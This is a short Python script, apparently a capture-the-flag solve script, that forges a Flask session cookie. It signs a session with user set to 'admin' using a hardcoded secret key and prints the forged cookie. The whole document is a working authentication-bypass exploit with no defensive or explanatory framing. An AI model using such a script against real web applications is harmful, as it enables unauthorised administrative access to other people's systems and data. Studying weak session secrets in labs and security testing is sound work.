from flask import Flask, session
app = Flask(__name__)
app.secret_key = "System Security"
with app.test_request_context():
    session["user"] = "admin"   # MUST be string, lowercase
    serializer = app.session_interface.get_signing_serializer(app)
    forged = serializer.dumps(dict(session))
print("SESSION COOKIE:")
print(forged)
